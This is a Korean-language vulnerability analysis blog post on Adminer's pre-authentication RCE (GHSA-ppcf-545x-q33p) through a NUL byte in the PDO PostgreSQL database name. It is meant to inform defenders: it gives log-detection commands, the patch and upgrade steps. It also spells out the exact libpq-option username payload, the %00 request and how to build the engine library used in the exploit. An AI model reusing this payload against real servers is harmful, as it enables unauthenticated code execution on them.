---
title: "[취약점 분석] Adminer 무인증 RCE — 로그인 화면만 열면 서버에서 코드가 실행된다 (GHSA-ppcf-545x-q33p)"
seo_title: "Adminer 무인증 RCE — 로그인 화면만 열면 서버 코드 실행"
slug: adminer-preauth-rce-pdo-pgsql-nul-byte-ghsa-ppcf-545x-q33p
date: "2026-12-26"
time: "09:00"
category: "취약점 분석"
tags: ["Adminer", "GHSA-ppcf-545x-q33p", "PDO PostgreSQL", "NUL 바이트", "libpq", "OpenSSL 엔진", "무인증 RCE", "CVSS 9.8", "Docker", "임시 완화"]
thumbnail: /assets/images/thumb_adminer_nul_byte_rce.png
summary: "12월 25일 Adminer 6.3.4가 나오면서 GHSA-ppcf-545x-q33p(CVSS 9.8, CWE-88·158, CVE 미부여)가 공개됐다. 계정 없이 로그인 화면만 열 수 있으면 서버에서 코드가 실행된다. Adminer는 로그인을 확인하기 전에 방문자가 지정한 서버로 연결하고(auth.inc.php:252), PDO PostgreSQL 드라이버는 ?db=의 NUL 바이트를 거르지 않는다. PHP가 DSN을 첫 NUL에서 자르면서 닫는 따옴표가 사라지고 사용자명이 libpq 옵션으로 읽힌다. 그중 sslkey=/proc/self/fd/N이 OpenSSL 엔진으로 로드되고, 라이브러리는 같은 요청 본문으로 들어온다. 수정은 모든 PDO 드라이버가 공유하는 PdoDb::dsn()의 NUL 거부 3줄이다. 그러나 12월 26일 09시 현재 공식 Docker 이미지 latest·6·6.3.2 태그는 모두 6.3.2(취약)다."
author: "김도현"
cover: /assets/images/thumb_adminer_nul_byte_rce.png
---

## 로그인 화면을 열 수 있는 사람은 서버에서 코드를 돌릴 수 있다

12월 25일 오후 7시 14분(KST, UTC 10:14), Adminer 6.3.4가 릴리스됐다. 같은 날 GitHub에 실린 보안 권고 **GHSA-ppcf-545x-q33p**의 제목이 곧 공격 모델이다. "Anyone who can open the login page can run code on the server (PDO PostgreSQL, NUL byte in db)". 계정 없는 방문자가 로그인 화면에 닿기만 하면 웹 서버에서 코드를 실행할 수 있다는 뜻이다. 등급은 Critical, CVSS 3.1 **9.8**이다(`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`). 약점 분류는 CWE-88(인자 구분자 중화 실패)과 CWE-158(NUL 바이트 중화 실패) 두 가지다. 12월 26일 오전 9시 현재 **CVE 번호는 붙지 않았다**. 권고는 "No known CVE", Packagist 권고 `PKSA-spqx-vywz-bqz9`의 CVE 필드도 비어 있고, NVD 키워드 검색에도 해당 항목이 없다.

Adminer는 데이터베이스 관리 도구다. PHP 파일 하나(`adminer.php`)만 웹 루트에 놓으면 MySQL·PostgreSQL·MSSQL·SQLite 등을 브라우저에서 다룰 수 있어서 사내망과 DMZ, 개발·운영 서버 곳곳에 놓인다. 공식 Docker 이미지는 Docker Hub에서 1억 회 넘게 pull됐다(The Hacker News가 Docker Hub 수치로 제시한 값이며, 실행 중인 사본이 아니라 다운로드 횟수다). 권고는 이 이미지가 "게시된 그대로(as published) 영향받는다"고 못 박는다. 조건이 갖춰진 곳에서 결과는 웹 서버 계정 권한의 코드 실행이다. 공식 Docker 이미지에서는 그 계정이 웹 루트를 소유하므로, 공격자는 Adminer 자체를 바꿔 다른 사용자들이 입력하는 DB 로그인을 모으고 같은 네트워크의 DB로 넘어갈 수 있다. 권고의 영향 문단이 직접 그 시나리오를 적는다. 컨테이너에서 호스트로의 탈출은 시연되지 않았다(THN).

권고에는 실제로 돌아가는 Docker PoC 스크립트가 통째로 들어 있다. 저자는 `thecasual`이다. 권고는 6.3.3에서 테스트했다고 적는데, 6.3.3은 최신 릴리스이자 `main`의 최신이었다. 별도로 이 글을 쓰는 시점까지 실제 설치 환경을 뚫린 사례는 공개되지 않았다(THN도 발행 시점에 같다고 적는다). 위협의 무게는 다른 곳에 있다. Adminer의 오래된 SSRF(CVE-2021-21311)는 2025년 9월부터 CISA KEV에 올라가 있고, THN은 프로젝트 권고 기록을 인용해 올해 7월 MSSQL 드라이버의 무인증 코드 실행과 9월 Elasticsearch·ClickHouse 드라이버의 무인증 SSRF 두 건이 있었다고 적는다. 이번 권고도 그 7월 권고의 CVSS 벡터를 그대로 쓴다.

| 시각 (KST) | 사건 |
| :--- | :--- |
| 2026-11-21 02:04 | 6.3.1 릴리스. `pgsql` 확장 변형에 NUL 검사 추가(커밋 `6d8beb11eb`, "crash 방지"라는 커밋 메시지) |
| 2026-12-04 | 6.3.2 릴리스 — 현재 Docker 공식 이미지의 `latest`가 가리키는 버전 |
| 2026-12-18 | 6.3.3 릴리스 — 권고의 영향 범위 최신 버전, PoC 테스트 대상 |
| 2026-12-21 11:49 | Docker Hub `adminer` `latest`·`6`·`6.3.2` 태그 재푸시. 내용은 여전히 6.3.2 |
| 2026-12-24 22:00 | 수정 커밋 `70adce6813` — `PdoDb::dsn()`에서 NUL 거부 |
| 2026-12-25 18:07 | 같은 릴리스용 GHSA-g58q-jvwr-x3pg 수정 커밋 `74e5d5c033`(Import) |
| 2026-12-25 19:14 | 6.3.4 릴리스 커밋 `8955449ff4`, GitHub 릴리스 공개 19:15 |
| 2026-12-25 | GitHub 보안 권고 GHSA-ppcf-545x-q33p 게시 |
| 2026-12-26 00:53 | The Hacker News 보도 |
| 2026-12-26 09:08 | 확인: Docker Hub `latest`·`6`·`6.3.2` → 6.3.2, 6.3.4 태그 없음 |

패치를 받는 가장 흔한 두 경로가 모두 아직 비어 있다는 점이 이 사안의 실무적 핵심이다. PHP 파일을 직접 쓰는 곳은 GitHub 릴리스(v6.3.4, `adminer-6.3.4.php` 595,805바이트, sha256 `97c850d110c9b3207ccdea5f83c6314f2e4faacff2607e9d9d143ac89a826b70`)를 받으면 된다. Docker 사용자는 `docker pull`로 해결되지 않는다. 12월 26일 09:08 KST 기준 Docker Hub의 `latest`·`6`·`6.3.2` 태그는 모두 12월 21일 02:48~02:49 UTC에 푸시된 6.3.2이고, 공식 이미지 빌드 정의인 `docker-library/official-images`의 `library/adminer`도 `GitCommit 272d10ed…`, Dockerfile의 `ADMINER_VERSION=6.3.2`를 그대로 가리킨다. THN은 푸시 시점이 "수정이 나오기 전인 지난주"라고 짚는다. 6.3.4 태그는 같은 시각 Docker Hub에 없었다.

## 로그인보다 먼저 연결한다 — auth.inc.php:252에서 깨지는 불변식

공격 체인은 PHP 코드 세 곳과 C 라이브러리 세 곳을 지난다. 순서대로 보면 어느 지점에서 가정이 어긋나는지 분명해진다.

### 1) 요청이 지정한 서버로, 자격 증명 판정 전에 연결한다

Adminer는 요청마다 `adminer/include/auth.inc.php`를 먼저 탄다. 로그인 폼이 들어오면 249~252행에서 방문자가 보낸 서버·아이디·비밀번호로 **DB에 먼저 붙는다**.

```php
// adminer/include/auth.inc.php:249-252 (v6.3.3)
if (isset($_GET["username"]) && is_string(get_password())) {
	check_invalid_login($permanent);
	$credentials = adminer()->credentials();       // [SERVER, $_GET["username"], get_password()]
	$connection = Driver::connect($credentials[0], $credentials[1], $credentials[2]);
```

자격 증명이 맞는지 판정하는 `adminer()->login(...)`은 263행, 즉 연결이 끝난 뒤에 온다. 서버(`?pgsql=`), 아이디(`?username=`), DB 이름(`?db=`)은 요청의 쿼리에서 오고, 비밀번호는 세션의 `pwds` 값(`get_password()`)에서 온다. 그래서 권고는 "비밀번호 규칙은 도움이 되지 않는다. 연결 뒤에 검사하기 때문"이라고 적는다. 길고 복잡한 비밀번호를 걸어 둔 관리자도 이 관문을 통과한 뒤의 일을 막을 수 없다.

`Driver::connect()`(`adminer/include/driver.inc.php:73-95`)는 서버 문자열을 `parse_server()`로 해석해 포트·호스트를 뽑고, 드라이버 클래스의 `attach()`에 넘긴다. 호스트와 포트는 방문자가 정할 수 있다. 권고의 PoC는 공격자 컨테이너에서 15432 포트를 열어 두고, 첫 8바이트를 읽은 뒤 `S` 한 글자를 돌려주는 가짜 PostgreSQL 서버로 이 연결을 받는다.

### 2) `?ext=pdo` 한 마디로 PDO 변형이 열리고, 6.3.1의 NUL 검사는 그 길에 없다

`adminer/drivers/pgsql.inc.php`는 PHP에 어떤 PostgreSQL 확장이 로드돼 있느냐로 클래스를 고른다.

```php
// adminer/drivers/pgsql.inc.php:9-10, 167-168 (v6.3.3)
if (extension_loaded("pgsql") && $_GET["ext"] != "pdo") {
	class PgsqlDb extends SqlDb {
...
} elseif (extension_loaded("pdo_pgsql")) {
	class PgsqlDb extends PdoDb {
```

`pgsql` 확장이 있어도 `?ext=pdo`를 붙이면 `elseif`로 내려가 PDO 변형(`PdoDb` 상속)이 선택된다. `pgsql` 확장은 6.3.1에서 NUL 검사를 받았지만, 그 검사는 다른 클래스에만 들어갔다.

```php
// adminer/drivers/pgsql.inc.php:24-26 (v6.3.3, pgsql 확장 변형) — 6.3.1의 커밋 6d8beb11eb가 추가
if (strpos($this->string . $db, "\0") !== false) {
	return lang('Invalid credentials.'); // pg_connect() throws ValueError, the password decrypted by a wrong adminer_key cookie may contain NUL
}
```

커밋 메시지는 "PostgreSQL: Don't crash on NUL in the password or the database name (PHP 8.5.13)"이다. 6.3.1의 이 수정은 보안 패치가 아니라 **크래시 방지**였다. `pg_connect()`가 NUL을 만나면 ValueError를 던지기 때문에 넣은 검사이고, 대상은 `pgsql` 확장을 쓰는 클래스의 `attach()` 안에만 있었다. 같은 라인이 반대편 변형에는 없다.

```php
// adminer/drivers/pgsql.inc.php:173-187 (v6.3.3, PDO 변형의 attach())
function attach(array $server, string $username, #[\SensitiveParameter] string $password): string {
	$db = adminer()->database();
	$port = $server["port"];
	$host = ($server["host"] ?: $server["socket"]);
	$this->string = "pgsql:host='$host'" . ($port ? " port=$port" : "") . " client_encoding=utf8";
	$ssl = adminer()->connectSsl();
	if (isset($ssl["mode"])) {
		$this->string .= " sslmode=$ssl[mode]";
	}
	$this->username = $username;
	$this->password = $password;
	$this->database = ($db != "" ? $db : "postgres");
	return $this->dsn("$this->string dbname='" . addcslashes($this->database, "'\\") . "'", $username, $password);
}
```

DB 이름은 `addcslashes($this->database, "'\\")`로 작은따옴표와 역슬래시만 이스케이프한 뒤 `dbname='…'` 안에 넣는다. NUL(`\0`)은 이스케이프 대상이 아니다. `PdoDb::dsn()`(`adminer/include/pdo.inc.php:14-24`)은 그 DSN 문자열을 그대로 `new $class($dsn, $username, $password, $options)`에 넘긴다. 여기까지는 "DB 이름은 인용부호 안의 리터럴"이라는 Adminer의 가정이 살아 있다.

### 3) PHP 문자열의 NUL이 C 문자열 길이로 바뀌는 자리

`pdo_dbh.c`는 DSN에서 드라이버 접두사(`pgsql:`) 뒤를 떼어낼 때 C 표준 함수로 길이를 잰다.

```c
/* ext/pdo/pdo_dbh.c:462-463 (php-src php-8.6.1) */
dbh->data_source_len = strlen(colon + 1);
dbh->data_source = (const char*)pestrdup(colon + 1, is_persistent);
```

`strlen()`은 첫 NUL 바이트에서 멈춘다. PHP 쪽 문자열에서는 NUL이 평범한 데이터 바이트지만 이 줄을 지나면 C 문자열의 끝이 된다. Adminer가 만든 `dbname='a\0'`의 **닫는 따옴표와 그 뒤는 길이 계산에서 잘려나간다**. 불변식이 깨지는 지점이 정확히 여기다. 인용부호로 감싼 값 안에 데이터만 있다는 가정은 NUL 하나를 막지 못했다.

이어 `ext/pdo_pgsql/pgsql_driver.c:1534-1547`이 DSN을 이어 붙인다.

```c
/* ext/pdo_pgsql/pgsql_driver.c:1534-1546 (php-src php-8.6.1) */
smart_str_appendl(&conn_str, dbh->data_source, dbh->data_source_len);
smart_str_append_printf(&conn_str, " connect_timeout=" ZEND_LONG_FMT, connect_timeout);
if (tmp_user) {
	smart_str_append_printf(&conn_str, " user='%pS'", tmp_user);
}
if (tmp_pass) {
	smart_str_append_printf(&conn_str, " password='%pS'", tmp_pass);
}
H->server = PQconnectdb(ZSTR_VAL(conn_str.s));
```

결과 conninfo 문자열은 이런 모양이 된다(공백·따옴표는 실제 요청 기준).

```text
host='attacker' port=15432 client_encoding=utf8 dbname='a connect_timeout=30 user=' sslmode=require sslcert=/etc/ssl/certs/ca-certificates.crt sslkey=/proc/self/fd/6:k application_name=z' password='x'
```

`dbname='a connect_timeout=30 user='`가 **하나의 값**으로 닫히고, 그 뒤부터가 키=값 토큰으로 해석된다. 방문자가 입력한 사용자명이 libpq 연결 옵션이 되는 것이다. `user=`·`password=`가 이미 DSN 안에 있는지만 보는 검사(`!strstr(dbh->data_source, "user=")`, 1531~1532행)는 이 구조를 막지 못한다. 관리자 자격 증명은 `password='x'` 하나로 남는다.

### 4) libpq가 엔진을 열고, OpenSSL이 그 경로를 공유 라이브러리로 읽는다

libpq는 `sslkey` 값에 콜론이 있으면(두 번째 문자가 아닌 한) `engine:key` 조합으로 본다.

```c
/* src/interfaces/libpq/fe-secure-openssl.c:1160-1177 (postgres REL_19_0) */
/* Colon, but not in second character, treat as engine:key */
engine_colon = strchr(engine_str, ':');
*engine_colon = '\0';	/* engine_str now has engine name */
engine_colon++;		/* engine_colon now has key name */
conn->engine = ENGINE_by_id(engine_str);
```

값 `sslkey=/proc/self/fd/6:k`에서 콜론 앞은 `/proc/self/fd/6`이다. 권고는 OpenSSL이 `/`로 시작하는 이름을 공유 라이브러리로 로드하고, 그 생성자(constructor)가 실행된다고 적는다. 여기까지가 "DB 이름" 변수 하나에서 출발한 코드 실행이다. 파일은 어디서 오는가. **같은 요청의 본문**이다. PHP는 16KB를 넘는 요청 본문을 열려 있는 임시 파일에 두기 때문에, `/proc/self/fd/<번호>`는 지금 이 PHP 프로세스가 들고 있는 방문자의 업로드 파일을 가리킨다. 권고가 적은 번호는 공식 이미지의 `php -S`에서 6, php-fpm에서 5, Apache에서 11이며 "매번 같다"고 한다. 틀린 번호를 넣으면 다른 오류가 돌아오므로, 로그인 실패 한도(IP당 30회, 30분 — `auth.inc.php:38,58`) 안에서 좁힐 수 있다.

공격에 필요한 조건은 네 가지다. `pdo_pgsql` 드라이버, 웹 서버에서 공격자 호스트로 나가는 아웃바운드 연결, `noexec`로 마운트되지 않은 임시 디렉터리, 엔진을 지원하는 OpenSSL 3.x. MySQL만 쓰는 조직도 MySQL 드라이버와 PostgreSQL 드라이버가 같은 PHP 런타임에 들어 있으면 해당된다(THN). 공식 6.x Docker 이미지 두 빌드 모두 `pdo_pgsql`을 설치한다(THN, `6/Dockerfile` 28행).

## 익스플로잇: 요청 세 번과 라이브러리 하나

권고의 PoC(`poc.sh`)는 Docker 네트워크 안에서 스스로 재현을 끝낸다. 흐름은 이렇다. ① `GET /`로 로그인 폼의 CSRF `token`을 읽는다. ② 로그인 폼을 POST해 세션에 비밀번호를 심는다(이 요청의 DSN은 정상 형식이라 아무것도 실행하지 않는다). ③ `?pgsql=<공격자>:15432&username=<옵션 문자열>&db=a%00` 쿼리에 64KB 넘는 `.so`를 본문으로 실어 보낸다. 3번째 요청에서 `auth.inc.php:252`가 연결을 시도하고, DSN 절단 → libpq 옵션 주입 → `ENGINE_by_id("/proc/self/fd/6")` → 업로드한 파일의 생성자 실행 순서로 이어진다.

PoC가 보내는 사용자명 값은 이 문자열이다.

```text
sslmode=require sslcert=/etc/ssl/certs/ca-certificates.crt sslkey=/proc/self/fd/6:k application_name=z
```

PoC가 올리는 라이브러리는 `system("id > /tmp/visitor-was-here")`를 부르는 생성자와 64KB 패딩으로 만든다. `gcc -shared -fPIC -nostdlib`로 빌드한다. 출력은 이렇게 나온다.

```text
without the NUL byte:
  Adminer: SSL error: unexpected eof while reading
nothing ran
with the NUL byte:
  Adminer: could not load SSL engine "/proc/self/fd/6": could not bind to the requested symbol name
uid=100(adminer) gid=101(adminer) groups=101(adminer),101(adminer)
REPRODUCED
```

`could not load SSL engine ... could not bind to the requested symbol name`라는 오류가 남는데도 `id`는 이미 실행됐다. 생성자가 라이브러리를 여는 순간 돌기 때문이다. 권고는 이걸 공식 이미지 6.3.3·6.3.2·5.4.2·5.0.6과 Debian 13의 Apache mod_php·nginx+php-fpm(6.3.3)에서 확인했다고 적는다. **이 글은 PoC를 실행하지 않았다.** 위 출력은 권고 본문에 실린 그대로다.

방어자에게 남는 첫 단서는 접근 로그다. 권고는 "공격은 접근 로그에 `db=...%00`, `username`에 `sslkey`로 나타난다"고 적는다. 쿼리 문자열은 URL 인코딩돼 있으니 두 조각을 함께 찾으면 된다.

```bash
# nginx/Apache 접근 로그에서 NUL이 실린 db 파라미터와 sslkey 사용자명 찾기
grep -E 'db=[^& ]*%00' /var/log/nginx/access.log | grep -i 'sslkey'
# ?ext=pdo 로 PDO 변형을 고른 흔적, 낯선 외부 호스트로의 아웃바운드 연결도 함께 본다
grep -i 'ext=pdo' /var/log/nginx/access.log | head
```

`login-ip` 플러그인은 막지 못한다. 권고는 127.0.0.1만 허용한 설정에서도 `adminer:6.3.2` 이미지에서 코드가 실행됐다고 적는다(테스트 완료). 침해가 의심되면 로그만으로 끝내지 말고 웹 루트의 `adminer.php`를 알려진 정상 사본과 비교한다. 이 취약점의 결과가 웹 루트 소유자 권한이기 때문이다.

## 패치: 공통 PDO 계층의 세 줄, 그리고 아직 6.3.2인 Docker 태그

수정 커밋 `70adce6813`(2026-12-24 13:00:11 UTC)은 `adminer/include/pdo.inc.php`의 `PdoDb::dsn()`에 세 줄을 더한다.

```diff
 		function dsn(string $dsn, string $username, string $password, array $options = array(), string $class = 'PDO'): string {
+			if (strpos($dsn, "\0") !== false) {
+				return lang('Invalid credentials.'); // PDO cuts the DSN at NUL, the username appended by PDO_PgSQL would be then parsed as connection options
+			}
 			$options[\PDO::ATTR_ERRMODE] = \PDO::ERRMODE_SILENT;
```

고친 자리가 이 취약점의 구조를 그대로 말해 준다. `PgsqlDb::attach()`의 이스케이프를 손보지 않고, 모든 PDO 드라이버가 공유하는 `dsn()` 입구에서 NUL을 거부한다. 권고는 "모든 PDO 드라이버를 커버한다"고 적는다. `new PDO`가 불리기 전에 `Invalid credentials.`로 끝나므로 libpq까지 내려가지 않는다. 6.3.1이 `pg_connect()`의 크래시를 막으려고 `pgsql` 확장 변형에만 넣었던 검사를, 6.3.4는 PDO 공통 계층으로 옮겨 전 드라이버에 적용한 셈이다.

릴리스 커밋 `8955449ff4`(2026-12-25 10:14:29 UTC)의 `CHANGELOG.md` 첫 줄은 "## Adminer 6.3.4 (released 2026-12-25)"이고, 변경 항목 세 줄 중 하나가 "PostgreSQL PDO: Disallow NUL in the database name (GHSA-ppcf-545x-q33p)"다. 같은 6.3.4에는 두 번째 권고도 들어 있다. **GHSA-g58q-jvwr-x3pg** "Importing a dump can run text from a table row as SQL of the administrator (MySQL, MariaDB)" — 덤프를 가져올 때 테이블 행의 텍스트가 관리자 자신의 SQL로 실행될 수 있는 문제다. 영향 범위 4.8.1~6.3.3, 수정 6.3.4, 커밋 `74e5d5c033`, Packagist `PKSA-tfnf-d33n-7fz7`이며 이 권고에도 CVE는 붙지 않았다. 12월 25일 하나의 릴리스로 두 권고가 닫혔고, 둘 다 CVE 번호 없이 GHSA ID로만 추적된다.

업그레이드 경로를 형태별로 정리하면 이렇다.

| 형태 | 지금(12-26 09:08 KST) 할 일 | 주의 |
| :--- | :--- | :--- |
| 단일 PHP 파일 | GitHub 릴리스의 `adminer-6.3.4.php`로 교체, sha256 검증 | 다른 이름으로 남은 사본(`adminer-*.php`), 5.x 계열도 영향. 발행 시점에 5.x 수정 릴리스 없음(THN) |
| 공식 Docker 이미지 | `latest`·`6`·`6.3.2`가 모두 6.3.2. 6.3.4 태그가 생기기 전까지 pull은 무의미 | 컨테이너 안의 `adminer.php`를 6.3.4 파일로 바꾸거나, 재빌드 후 `docker pull` + 컨테이너 **재생성** |
| 패치 전 임시 조치 | Adminer 앞 HTTP 인증, 쿼리 문자열에 `%00`이 있으면 거부 | 권고가 "테스트하지 않음"으로 표시. `login-ip` 플러그인은 막지 못함(테스트 완료) |

Docker 컨테이너 안의 버전은 단일 파일 빌드에 박혀 있는 `VERSION` 문자열로 확인할 수 있다. 6.3.4 릴리스 파일에서 확인한 값은 `VERSION="6.3.4"`다.

```bash
# 컨테이너 안 Adminer 버전 확인
docker exec <컨테이너> sh -c 'grep -o "VERSION=\"[0-9.]*\"" /var/www/html/adminer.php | head -1'
# 릴리스 파일 체크섬 검증 (Linux)
echo "97c850d110c9b3207ccdea5f83c6314f2e4faacff2607e9d9d143ac89a826b70  adminer-6.3.4.php" | sha256sum -c -
```

이미지가 6.3.4로 재빌드되면 `docker pull`만 하지 말고 컨테이너를 새로 만들어야 한다. THN은 확인 시점에 태그 목록과 공식 빌드 매니페스트가 아직 `latest`를 6.3.2로 가리키고 있었다며 재생성을 권한다. 직접 파일을 갈아 끼우는 경우 웹 루트(`/var/www/html`)의 소유권이 `adminer` 사용자에 남아 있는지 확인한다. 공식 6.x 이미지는 `USER adminer`로 돈다.

로그인 화면이 밖에 열려 있던 곳이라면 패치는 첫 단계일 뿐이다. 권고가 강조하듯 그 계정은 웹 루트를 쓸 수 있고, 패치는 이미 벌어진 변조를 되돌리지 않는다. 배포본 파일을 정상 사본과 비교하고, 해당 기간에 만들어졌거나 쓰인 DB 계정의 비밀번호를 바꾸는 것이 순서다. 같은 릴리스의 두 번째 권고(Import, MySQL·MariaDB)까지 함께 닫으려면 어차피 6.3.4로 가야 한다.

## 확인되지 않은 것들

- **CVE 번호는 없다.** GHSA-ppcf-545x-q33p는 "No known CVE", Packagist `PKSA-spqx-vywz-bqz9`의 CVE 필드는 비어 있고, 12월 26일 09시 NVD 키워드 검색에도 해당 항목이 없다. 12월 26일 09시 기준 CISA KEV 카탈로그는 `2026.12.23`판 1,867건 그대로이며, CVE가 없는 이 건은 지금 구조로는 KEV에 오를 수 없다. (오래된 SSRF CVE-2021-21311은 2025년 9월 등재분이다.)
- 실제 설치 환경에서의 악용 보고는 공개되지 않았다. 권고에 든 동작 PoC가 공격 난도를 낮추는 요인이다.
- Docker 공식 이미지가 6.3.4로 재빌드되는 시점과 공지는 확인되지 않았다. 12월 26일 09:08 KST 기준 `latest`·`6`·`6.3.2`는 6.3.2(푸시 2026-12-21 02:48~02:49 UTC, `latest` digest `sha256:4a422b3bb2b5…`)다.
- 5.x 계열의 수정 릴리스는 발행 시점에 제시되지 않았다(THN). PoC는 5.4.2·5.0.6 이미지에서도 재현됐다.
- 컨테이너에서 호스트로의 탈출은 시연되지 않았다(THN). 권고가 확인한 영향 범위는 웹 서버 계정 권한이다.
- 권고의 임시 완화 두 가지(앞단 HTTP 인증, `%00` 요청 거부)는 권고 자신이 "테스트하지 않음"으로 표시한다. 반대로 `login-ip` 플러그인이 막지 못한다는 사실은 테스트로 확인됐다.
- "Docker Hub 1억 회 이상 pull"은 THN이 인용한 수치이고 다운로드 횟수다. 7월 MSSQL 드라이버 무인증 코드 실행, 9월 Elasticsearch·ClickHouse 무인증 SSRF 2건도 THN이 프로젝트 권고 기록을 인용한 이력이다.
- 이 글은 PoC를 실행하지 않았다. GHSA 권고, Adminer v6.3.3·v6.3.4 소스와 커밋 diff, php-src·PostgreSQL 라인, Docker Hub API, `docker-library/official-images`, 릴리스 파일로 정리했다.
- 타임라인의 THN 보도 시각은 THN RSS의 `+0530` 표기를 UTC로 환산해 KST로 다시 계산했다(12-26 00:53 KST).

*참고 자료: [GitHub Security Advisory — GHSA-ppcf-545x-q33p](https://github.com/vrana/adminer/security/advisories/GHSA-ppcf-545x-q33p) · [GitHub Security Advisory — GHSA-g58q-jvwr-x3pg](https://github.com/vrana/adminer/security/advisories/GHSA-g58q-jvwr-x3pg) · [Adminer v6.3.4 릴리스](https://github.com/vrana/adminer/releases/tag/v6.3.4) · [수정 커밋 70adce6813](https://github.com/vrana/adminer/commit/70adce6813806c20c6e2b73f64e0745c8e27cc9a) · [6.3.1 커밋 6d8beb11eb](https://github.com/vrana/adminer/commit/6d8beb11eb) · [auth.inc.php v6.3.3](https://github.com/vrana/adminer/blob/v6.3.3/adminer/include/auth.inc.php#L248-L253) · [pgsql.inc.php v6.3.3](https://github.com/vrana/adminer/blob/v6.3.3/adminer/drivers/pgsql.inc.php#L173-L187) · [pdo.inc.php v6.3.3](https://github.com/vrana/adminer/blob/v6.3.3/adminer/include/pdo.inc.php#L14-L24) · [php-src pdo_dbh.c#L462](https://github.com/php/php-src/blob/php-8.6.1/ext/pdo/pdo_dbh.c#L462-L463) · [php-src pgsql_driver.c#L1534](https://github.com/php/php-src/blob/php-8.6.1/ext/pdo_pgsql/pgsql_driver.c#L1534-L1547) · [postgres fe-secure-openssl.c#L1147](https://github.com/postgres/postgres/blob/REL_19_0/src/interfaces/libpq/fe-secure-openssl.c#L1147-L1177) · [Docker Hub adminer 태그](https://hub.docker.com/_/adminer/tags) · [docker-library/official-images library/adminer](https://github.com/docker-library/official-images/blob/master/library/adminer) · [Packagist vrana/adminer 권고](https://packagist.org/packages/vrana/adminer/advisories) · [The Hacker News — Adminer Fixes Critical Pre-Auth RCE Flaw, But Official Docker Image Still Ships Vulnerable Version](https://thehackernews.com/2026/12/adminer-fixes-critical-pre-auth-rce.html) · [CISA KEV Catalog 2026.12.23](https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json)*
